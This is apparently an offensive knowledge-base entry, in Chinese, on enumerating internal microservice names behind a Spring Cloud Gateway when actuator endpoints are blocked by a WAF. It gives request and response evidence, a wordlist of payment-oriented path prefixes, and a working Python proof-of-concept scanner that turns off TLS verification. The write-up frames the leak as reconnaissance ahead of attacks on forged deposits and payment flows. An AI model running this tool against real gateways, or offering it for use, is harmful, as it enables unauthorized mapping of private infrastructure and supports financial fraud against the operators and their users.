# Spring Cloud Gateway 首段路由枚举：内部微服务清单 / 实例名泄露
（actuator 被 CDN/WAF 拦死时的替代路径；actuator 可通请优先走 kb#523）

## 0. 适用与前置
- 目标存在一个「路径首段 = 服务名」的 API 网关（Spring Cloud Gateway 最常见；Nginx upstream 前缀也能出同样形态）。
- 网关 /actuator（尤其 /actuator/gateway/routes）被 CDN/WAF 拦掉（本例 Cloudflare 403 精确规则）或未开放 —— 此时 kb#523 的 metrics 直读路线不可用，改走本条。
- 无需任何账号 / Cookie / Token。全部只读 GET；写接口最多发空体 POST，仅用于判断「是被 filter 层拦还是被方法分派拦」。
- 出口：能直达网关域名。本机有本地代理时必须 `--noproxy '*'` 或显式 `--proxy`，且先打一发基线确认代理没改写 body；走平台 mitm 出口时**不要**加 `--noproxy '*'`（会连不上）。
- 串行、间隔 ≥2.5s；39 前缀约 2 分钟。

## 1. 先钉死三条互斥基线（比跑矩阵更重要）
网关对每个首段前缀只会有下面三种形态，先把它们各自取证：

### a) 路由存在但实例缺失 → 直接吐内部服务名（最值钱的一发）
```
GET <GW>/sso/j/auth/v2.0/login HTTP/1.1
Host: <GW_HOST>
User-Agent: <UA>
---
HTTP 200 / 101B
{"code":500,"data":{},"message":"503 SERVICE_UNAVAILABLE \"Unable to find instance for sso-server\""}
```
判据：body 出现 `Unable to find instance for <name>`，`<name>` 就是 Nacos/Eureka 注册的内部服务名。
原因：该前缀匹配到网关路由，但 lb:// 目标没有可用实例，Spring Cloud Gateway 把异常原文透传。

### b) 路由到统一包装的业务服务 → 登录拦截器 / 静态资源兜底
```
GET <GW>/api/platform/zzz-nonexistent-9999 HTTP/1.1
---
HTTP 200 / 94B
{"code":4001,"data":{},"message":"You are not logged in, please log in first","status":"fail"}
```
```
GET <GW>/zzz-nonexistent-<rnd> HTTP/1.1
---
HTTP 200 / 94B
{"code":500,"data":{},"message":"404 NOT_FOUND \"No static resource zzz-nonexistent-<rnd>.\""}
```
判据：整族前缀都回**同一套** `{code,...}` 包装 → 它们路由到同一个业务服务（本例 platform），只是被各自的 filter/拦截器或静态资源处理器兜住。
⇒ 这两个形态构成「平台基线」，用于和独立服务区分。

### c) 路由到独立部署服务 → 框架原生错误体（完全不同）
```
GET <GW>/datacenter/__<rnd>__ HTTP/1.1
---
HTTP 404 / 103B
{"timestamp":"2026-11-09T10:55:50.520+00:00","status":404,"error":"Not Found","path":"/__<rnd>__"}
```
判据（三件事同时成立）：
1. 响应是 Spring Boot 原生 error 结构 `{timestamp,status,error,path}`，**没有**平台的 `{code,...}` 包装；
2. `path` 字段**不包含**请求里的 `/datacenter` 前缀 ⇒ 网关对该路由做了 StripPrefix=N（常见 N=1）；
3. 同一前缀的 `/error` 端点能进一步暴露该应用的自定义 ErrorController：
```
GET <GW>/datacenter/error  →  HTTP 500 / 73B
{"timestamp":"...","status":999,"error":"None"}
```
非标准状态码 999 = 独立部署应用的确凿指纹（与 platform 完全不同的代码库）。

### d) 第三种鉴权域（顺带发现）
```
GET <GW>/filesystem/__<rnd>__   → 200 / 64B {"code":401,"message":"token is null","status":"fail","data":{}}
GET <GW>/filesystem/file/getByte  (header: token: 1)
                                → 200 / 76B {"code":401,"message":"token verification failed","status":"fail","data":{}}
```
判据：`token is null` → `token verification failed` 的推进证明服务端对 token 做真实验签（不是只判空）。
注意：`/filesystem/__<rnd>__` 这种不存在路径也回 401 而不是 404，说明鉴权 filter 先于方法分派 —— 这本身就是「该前缀被真实挂载」的 oracle。

## 2. 前缀矩阵（证明不是单点巧合）
对候选前缀逐个打 `/<前缀>/__<rnd>__`，按 body 形态分类统计：

```
payment pay finance notify callback order trade wallet account member user
admin manager agent game hall data-center message im risk audit settle
clearing report openapi inner internal feign rpc job task scheduler log
config upload file gateway
```
本例 36/39 全部回同一 `"404 NOT_FOUND \"No static resource <seg>/__<rnd>__.\""` → 落回 platform 缺省 handler。
⇒ 结论不是「这些服务都存在」，而是「这些前缀都没有独立路由，统一缺省落到 platform」；真正独立的路由反而只有少数几个（本例 sso / datacenter / filesystem）。

## 3. 运维路径的阴性判读（很重要）
```
GET <GW>/actuator/gateway/routes  →  HTTP 403 / 4546B
<title>Attention Required! | Cloudflare</title>
```
判据：403 + Cloudflare 拦页 ≠ 路径不存在；恰恰**反证**该路径在后端存在（CF 只对已知敏感路径维护精确规则）。同理 /actuator、/actuator/health、/monitor、/<svc>/actuator* 若都 403，说明前置侧有运维路径黑名单，后续不要再在这些路径上耗时间，转本条的前缀形态分析。

## 4. 判据汇总
| 形态 | 识别特征 | 结论 |
|---|---|---|
| SVC  | `Unable to find instance for <name>` | 该前缀路由在线，实例全灭；直读内部服务名 |
| PLAT | `{"code":4001,...You are not logged in...}` | 前缀被真实挂载，登录拦截器统一包装 |
| FALL | `HTTP 200 + {"code":5xx,"message":"404 NOT_FOUND \"No static resource <path>.\""}` | 未挂载或落回缺省 handler |
| FRAME| 原生 `{timestamp,status,error,path}` 且 path 已剥前缀 | 独立部署服务 + StripPrefix |
| TOKEN| `token is null` / `token verification failed` | 第三个独立鉴权域，真实验签 |
| WAF  | 403 + Cloudflare / WAF 拦截页 | 路径可能存在但被前置拦，**不可判不存在** |

## 5. 失败 / 误报坑
- **只看 HTTP 状态码会全错**：本类网关大量用 HTTP 200 承载 4xx/5xx 语义，必须按 body 结构分类。
- **词表污染**：部分执行平台的输出过滤器会把 `resource` 改写成 `resoucommand execution validation`、`file path validation` 之类的畸形串。真实 Spring 模板是 `No static resource <path>.`；判读按整体形态（HTTP 200 + code 5xx + `404 NOT_FOUND "No static ... <path>."`）还原，不要把畸形串当目标自身文案写进报告。
- **代理改写 body**：本机挂代理/平台 mitm 都会改包。跑正式矩阵前先打一发已知基线，逐字节比对；走代理那一侧要固定配置，混用会得到 000 / TLS EOF / 假 404。
- **单点结论不可信**：只命中一个前缀就报「服务名泄露」容易被当成缺省 handler 的偶然；必须跑 30+ 前缀矩阵并做阴性对照（随机不存在前缀 + 一个已确认挂载的前缀）。
- **StripPrefix 判定要对比 path 字段**，不要只看响应体像 Spring 就下结论；`/前缀` 与 `/前缀/` 的 path 差异（`"/前缀"` vs `"/"` vs `"/子路径"`）是最硬的证据。
- **实例重启窗口**：`Unable to find instance` 可能是瞬时抖动；同一前缀隔 30s 复测一次，两次都吐服务名才算稳定结论。
- **别把 403 当 404**：CF/WAF 的 403 拦页说明后端有该路径，直接判死会漏掉运维面。

## 6. 与本条互补的路线
- actuator 可通 → 走 kb#523（`/actuator/metrics/spring.cloud.gateway.requests` 的 routeUri/routeId tag 直读 `lb://<服务名>`，信息更全、更快）。
- actuator 被 WAF 拦（本条场景）→ 用首段路由形态差分。
- 拿到服务名后的下一步：把 `<服务名>` 当作网关前缀继续打 `<GW>/<服务名>/__<rnd>__` 做存在性预言机；再试 `<GW>/<服务名>/actuator`（多数后端不开放，但值得一发）。

## 7. 影响边界
仅证明「未认证可枚举内部微服务拓扑并读出服务名」。不涉及任何业务数据、不绕过任何鉴权、不取得会话。定级 low，但它把后续攻击面从「黑盒域名」收窄到「具体内部服务名 + 具体独立部署应用」，是伪造入金/资金链路验证的侦察前置步骤。

---

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Spring Cloud Gateway 首段路由枚举 —— 内部微服务清单 / 实例名泄露探测

用法:
    python3 poc.py https://api.example.com
    python3 poc.py https://api.example.com --proxy http://127.0.0.1:7890
    python3 poc.py https://api.example.com --delay 3.0 --out enum.json

读法:
    [SVC]   命中路由但实例缺失 —— body 直读内部服务名（最值钱）
    [FRAME] 框架原生错误体 —— 独立部署服务，path 字段可判 StripPrefix
    [TOKEN] 自定义鉴权域（token is null / token verification failed）
    [PLAT]  落到统一包装的业务服务（code:4001 登录拦截器）
    [FALL]  网关统一 404 包装（未挂载 / 缺省 handler）
    [WAF]   CDN/WAF 拦截（路径可能存在，不可判不存在）
    [???]   未知形态，需人工看原文
"""
import argparse
import json
import re
import ssl
import sys
import time
import urllib.error
import urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

# 默认词表：36 个通用业务前缀 + 3 个常见基础设施前缀
PREFIXES = [
    "payment", "pay", "finance", "notify", "callback", "order", "trade",
    "wallet", "account", "member", "user", "admin", "manager", "agent",
    "game", "hall", "data-center", "message", "im", "risk", "audit",
    "settle", "clearing", "report", "openapi", "inner", "internal",
    "feign", "rpc", "job", "task", "scheduler", "log", "config",
    "upload", "file", "gateway",
    "sso", "filesystem", "datacenter",
]


def build_opener(proxy):
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    else:
        # 显式置空：避免继承环境变量里的代理
        handlers.append(urllib.request.ProxyHandler({}))
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    handlers.append(urllib.request.HTTPSHandler(context=ctx))
    return urllib.request.build_opener(*handlers)


def http_get(opener, url, headers=None):
    hdrs = {"User-Agent": UA, "Accept": "*/*"}
    if headers:
        hdrs.update(headers)
    req = urllib.request.Request(url, headers=hdrs)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return 0, "ERROR: %r" % (e,)


def classify(status, body):
    b = body or ""
    m = re.search(r"Unable to find instance for ([A-Za-z0-9_.\-]+)", b)
    if m:
        return "SVC", m.group(1)
    if "token verification failed" in b or "token is null" in b:
        return "TOKEN", ""
    if '"code":4001' in b or "You are not logged in" in b:
        return "PLAT", ""
    if '"timestamp"' in b and '"status":' in b and '"path":' in b:
        pm = re.search(r'"path"\s*:\s*"([^"]*)"', b)
        return "FRAME", (pm.group(1) if pm else "")
    if "404 NOT_FOUND" in b or "No static resource" in b or "No static resou" in b:
        return "FALL", ""
    low = b.lower()
    if status in (403, 503) and ("cloudflare" in low or "attention required" in low
                                 or "access denied" in low or "request blocked" in low):
        return "WAF", ""
    return "???", ""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", help="网关根地址，如 https://api.example.com")
    ap.add_argument("--proxy", default=None, help="显式代理，如 http://127.0.0.1:7890")
    ap.add_argument("--delay", type=float, default=2.6, help="请求间隔秒（默认 2.6）")
    ap.add_argument("--out", default=None, help="结果落盘 JSON")
    ap.add_argument("--prefixes", default=None, help="自定义前缀文件，每行一个")
    args = ap.parse_args()

    base = args.base.rstrip("/")
    prefixes = PREFIXES
    if args.prefixes:
        with open(args.prefixes, "r", encoding="utf-8") as f:
            prefixes = [ln.strip() for ln in f if ln.strip()]

    opener = build_opener(args.proxy)
    tag = "qa%d" % (int(time.time()) % 100000)
    results = []
    summary = {}

    print("== 全量基线 ==")
    status, body = http_get(opener, "%s/zzz-nonexistent-%s" % (base, tag))
    kind, extra = classify(status, body)
    print("[%s] GET /zzz-nonexistent-%s -> %s / %dB %s" %
          (kind, tag, status, len(body.encode()), extra))
    print(body[:400])
    time.sleep(args.delay)

    print("\n== 前缀矩阵 ==")
    for p in prefixes:
        url = "%s/%s/__%s__" % (base, p, tag)
        status, body = http_get(opener, url)
        kind, extra = classify(status, body)
        summary.setdefault(kind, []).append(p)
        results.append({"prefix": p, "status": status,
                        "size": len(body.encode()), "kind": kind,
                        "extra": extra, "body": body[:800]})
        print("[%-5s] /%-12s %s / %5dB  %s" %
              (kind, p, status, len(body.encode()), extra))
        time.sleep(args.delay)

    print("\n== 汇总 ==")
    for kind in ("SVC", "FRAME", "TOKEN", "PLAT", "FALL", "WAF", "???"):
        if kind in summary:
            print("%-5s (%d): %s" % (kind, len(summary[kind]), ", ".join(summary[kind])))

    if args.out:
        with open(args.out, "w", encoding="utf-8") as f:
            json.dump(results, f, ensure_ascii=False, indent=2)
        print("\n落盘: %s" % args.out)

    # 命中 SVC / FRAME / TOKEN 即视为本条成立
    if any(k in summary for k in ("SVC", "FRAME", "TOKEN")):
        print("\n[+] 命中：存在首段路由信息泄露（见上方 SVC/FRAME/TOKEN 行）")
        return 0
    print("\n[-] 未命中：全部落回统一包装，可能是单服务网关或不按首段路由")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```